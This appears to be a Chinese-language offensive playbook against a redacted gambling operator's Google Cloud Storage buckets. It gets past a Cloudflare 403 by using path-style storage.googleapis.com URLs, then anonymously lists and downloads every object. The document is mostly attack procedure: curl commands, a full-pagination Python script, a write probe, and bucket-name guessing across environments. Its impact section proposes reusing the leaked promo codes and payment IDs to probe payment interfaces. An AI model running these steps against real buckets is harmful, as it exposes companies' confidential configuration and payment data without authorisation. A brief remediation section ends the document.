# 域名型 GCS 桶：Cloudflare 403 时用 storage.googleapis.com path-style 直读（匿名 ListBucket + GetObject）

## 摘要
域名型 GCS 桶（bucket 名 = 完整 host，如 `cms-ui-data-dev1.<operator-domain>`）以 CNAME 挂 Cloudflare 时，
CF 托管规则会对该 host 的**所有路径**统一返回 4550~4552B 的 403 `Attention Required! | Cloudflare`，
单看前台会误判「桶不可访问」。而 GCS 同时提供 `https://storage.googleapis.com/<bucket>/<object>`
的 path-style 入口，该域名不在 CF 规则内，请求直达桶的 IAM 判定。
桶 ACL 若授予 `allUsers` 的 `storage.objects.list` + `storage.objects.get`，
即可匿名列全量键并直读全部对象；写入由 IAM 拒绝（`storage.objects.create` 403），属**匿名只读信息泄露**。

staging/tst 桶通常是生产桶（prd）的同构旧快照，额外含测试开关与完整促销码/支付渠道参数，
是后续支付接口、参数校验复用的高价值情报源。

## 实例清单（同族域名型 CMS 桶，逐环境实测）
| 桶 | 前台 | path-style 入口 | 说明 |
|---|---|---|---|
| `cms-ui-data-dev1.<operator-domain>` | 403 / 4550B CF 页 | 200 `ListBucketResult` | 27 国 banners/menus/pages/layouts/payments/feature-configs + 根级 `promo-codes`（66,874B） |
| `cms-ui-data-dev2.<operator-domain>` | 403 / 4552B CF 页 | 200 | 同构 staging 快照 |
| `cms-ui-data-tst.<operator-domain>` | 403 / 4552B CF 页 | 200 / 1530B（`?max-keys=3`） | 首个 `/` 后 `<NextMarker>AO/banners/4159/mobile/en`，`<Contents><Key>AO/banners/4159/desktop/en</Key>`；主机名从 tst/hl SPA 构建桶的 `ENVIRONMENT_DATA.cmsApiEndpoint` 还原 |
| `cms-ui-data-prd.<operator-domain>` | 同模式 | 200 | 生产同构，只读对照 |
| `cms-ui-data-hl.<operator-domain>` | 403（按 `-hl` 主机规则） | 200 | 19 国品牌/渠道/支付配置 |

结论：**同一套 operator 的三个环境（prd/dev/tst）桶全部未清理**，编码/前缀结构一致，只是对象集合不同。
找到一套就能按同族命名（`<sys>-ui-data-prd|dev1|dev2|tst|stg|hl`）横向推开。

## 入口
```
https://cms-ui-data-dev1.<operator-domain>/
https://cms-ui-data-tst.<operator-domain>/                      # 同族 tst，同一利用点
https://storage.googleapis.com/cms-ui-data-dev1.<operator-domain>/   # 绕过入口
https://storage.googleapis.com/cms-ui-data-tst.<operator-domain>/    # 绕过入口
```
桶名来源：目标 SPA 主 bundle（`main.<hash>.esm.js`）里的 `cmsApiEndpoint` / `apiBase`；
或页面/HAR 里的 `*.storage.googleapis.com/<bucket>`、`<bucket>.storage.googleapis.com`；
构建桶里的 `ENVIRONMENT_DATA`（JSON）也会直接给出同族桶名。

## 前置条件
- 零 Cookie / 零 Authorization / 零签名，全程只读 GET。
- 能访问 443；本机有系统代理时必须 `--noproxy '*'` 直连复测（mitm 会改写/截断 XML，污染判定）。
- 桶 ACL 授予 `allUsers storage.objects.list`（列表）和/或 `storage.objects.get`（读对象）。
- 命名可先猜：`<sys>-ui-data-prd|dev1|dev2|tst|stg`、`<brand>-cdn|assets|staging-cdn` 等。

## 步骤

### 0) 前台基线：确认是 CF 拦而不是桶私有
```bash
curl -sk -D - -o /dev/null 'https://cms-ui-data-dev1.<operator-domain>/?prefix=NA/&delimiter=/'
# HTTP/2 403
# content-length: 4550
# <title>Attention Required! | Cloudflare</title>
```
只拿这一发会误判；务必继续走 path-style。

### 1) path-style 直连 GCS（一发定性 / ListBucket）
```bash
curl -s --noproxy '*' -D - \
  'https://storage.googleapis.com/cms-ui-data-dev1.<operator-domain>/?prefix=NA/&delimiter=/'
```
```xml
HTTP 200   content-length: 1453   content-type: application/xml
<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>cms-ui-data-dev1.<operator-domain></Name>
  <Prefix>NA/</Prefix>
  <CommonPrefixes><Prefix>NA/banners/</Prefix></CommonPrefixes>
  <CommonPrefixes><Prefix>NA/payments/</Prefix></CommonPrefixes>
  ...
</ListBucketResult>
```

tst 桶的最小复核（连 `<Prefix>` 都不用给）：
```bash
curl -s --noproxy '*' 'https://storage.googleapis.com/cms-ui-data-tst.<operator-domain>/?max-keys=3'
# 200 1530B application/xml
# <Name>cms-ui-data-tst.<operator-domain></Name>
# <NextMarker>AO/banners/4159/mobile/en</NextMarker><IsTruncated>true</IsTruncated>
# <Contents><Key>AO/banners/4159/desktop/en</Key><LastModified>2026-04-08T10:06:17.035Z</LastModified>
```

### 2) 枚举国家 / 组件前缀
```bash
curl -s --noproxy '*' \
  'https://storage.googleapis.com/<bucket>/?delimiter=/' | grep -o '<Prefix>[^<]*'
# 根级 NextMarker / CommonPrefixes 直接给出真实国家码，换 NA 为 AO/NG/KE/TZ/UG/ZM/CM/SN/CI/MZ/…
# 组件前缀典型：banners/ bottom-bar-menus/ burger-menus/ casino-categories/ casino-game-providers/
#               casino-games/ feature-configs/ help-menus/ information-menus/ layouts/ pages/ payments/
#               promotions/ smart-banners/ sports/ static-blocks/ top-bar-menus/ user-menus/
```

### 3) 匿名 GetObject（重点对象）
```bash
B=https://storage.googleapis.com/cms-ui-data-dev1.<operator-domain>
curl -s --noproxy '*' "$B/NA/feature-configs/payment-and-withdraw/desktop/en"  # 200 json 908B：KYC/提现阈值/支付开关
curl -s --noproxy '*' "$B/NA/payments/desktop/en"                               # 200 json：渠道名 + paymentId
curl -s --noproxy '*' "$B/promo-codes" -o promo.json                            # 200 json 66,874B：促销码数组
```
键名规律（可直接拼，不必先 list）：
```
<国家码>/<对象类型>/[<数字ID|slug>/]desktop|mobile/<语言>
```

### 4) 全量分页（XML v1 用 marker/NextMarker）
```python
import urllib.request, re, urllib.parse
H = 'https://storage.googleapis.com/<bucket>/'
marker, n = '', 0
while True:
    q = {'max-keys': '1000'}
    if marker: q['marker'] = marker
    d = urllib.request.urlopen(urllib.request.Request(
        H + '?' + urllib.parse.urlencode(q),
        headers={'User-Agent': 'Mozilla/5.0'}), timeout=30).read().decode('utf-8', 'replace')
    keys = re.findall(r'<Key>([^<]+)</Key>', d); n += len(keys)
    print(len(keys), keys[:2])
    m = re.search(r'<NextMarker>([^<]+)</NextMarker>', d)
    if '<IsTruncated>true' not in d or not m: break
    marker = urllib.parse.quote(m.group(1), safe='')
print('total', n)
```

### 5) 写权限否定（只做一次随机键，随后 DELETE 证明未落地）
```bash
K=artex-probe-$(date +%s)-$RANDOM
curl -s -X PUT --data 'probe' -w '\n%{http_code}\n' \
  "https://storage.googleapis.com/<bucket>/$K"
# 403  <Code>AccessDenied</Code>
#      Anonymous caller does not have storage.objects.create access to the Google Cloud Storage object.
curl -s -X DELETE -w '\n%{http_code}\n' "https://storage.googleapis.com/<bucket>/$K"
# 404  <Code>NoSuchKey</Code>     ← 对象从未创建，确认无副作用
```

### 6) 阴性对照（必做，排除假阳性）
- dev/stg/tst 变体命名与随机子域应 `NXDOMAIN`（证明桶真实存在，不是泛解析）；
- 不存在的对象键应返回 `404 NoSuchKey`（排除「全 200」catch-all）；
- 不存在的桶应返回 `404 NoSuchBucket`（排除泛化 200）；
- 随机前缀（如 `ZZQNOPE/`）应 `200` 空列表 + `IsTruncated=false`（说明列表语义真实）；
- 桶元数据 `?acl / ?cors / ?lifecycle / ?location / ?uploads` → 403 `storage.buckets.get`
  （说明只有对象查看权限，未拿到桶管理权）；
- `?policy` 会被 GCS 当成列表参数回键列表，**不要**误读成「桶策略泄露」。

## 判据
| 观察 | 判定 |
|---|---|
| 前台 403 + 4550~4552B CF 页，storage.googleapis.com 同桶 200 + `<ListBucketResult>` + 真实 `<NextMarker>` | 匿名 ListBucket 成立 |
| 对象 GET 200 且 `content-type` 为业务类型（json/img） | 匿名 GetObject 成立 |
| PUT 403 `storage.objects.create` + DELETE 404 `NoSuchKey` | 只读，仅信息泄露 |
| 随机子域 NXDOMAIN | 命名非泛解析，桶真实存在 |
| `AccessDenied`（list）但已知键 GET 200 | list 关、read 开，改走已知键字典直读 |
| `NoSuchBucket` | 桶名/区域错 |
| 返回站点 HTML 首页 | 该 host 只是 CDN 回落，不是桶前端 |

## 常见失败原因
1. **走系统代理**：XML 被改写/截断/体积异常 → 一律 `--noproxy '*'` 复测。
2. **CF 边缘缓存**：`cf-cache-status: HIT`、`max-age=10`，短时间重复翻页拿到同一页 → 换随机 query 或等 10s。
3. **用了 `?list-type=2`**：该桶走 XML v1 语义，用 `prefix=` / `delimiter=` / `marker=`，翻页看 `NextMarker`。
4. **只测前台**：CF 的 403 与桶私有无法区分，必须换 path-style 入口再判定。
5. **直接打 `storage.googleapis.com/storage/v1/b/<bucket>/o`（JSON API）**：可能返回不同 ACL 结果，
   以 XML v1 与 JSON v2 双通道交叉确认为准。
6. **只试一个环境**：prd 桶收紧不代表 dev/tst 桶收紧了；三个环境各发一发（同族命名批量猜）。

## 影响与后续
- 泄露面：多国家站的 banners/menus/pages/layouts/payments/feature-configs 运营配置、
  根级 `promo-codes` 促销码全表、`payments` 里的渠道名 + `paymentId`。
- 后续复用：`paymentId` / 渠道清单可直接喂给支付接口探测与参数校验；
  `feature-configs` 暴露 KYC 与提现阈值、支付开关，可用于业务逻辑验证；
  键名清单本身是找 `.json/.env/.bak/export` 的高价值字典。
- 定级 medium：匿名只读运营情报，无凭据、无写入。多个环境实例叠加时可上调关注度（未清理面广）。

## 修复
- 桶 IAM 移除 `allUsers` 的 `storage.objects.list`；只保留必要的对象级 `get`，或改私有桶 + 签名 URL/CDN。
- 禁止桶根可列举；staging/tst 桶与生产同权，需单独收紧（dev/tst 桶常被遗忘）。
- 若必须公网分发，用 CDN 回源私有桶，并关掉 `allUsers` 列表权限。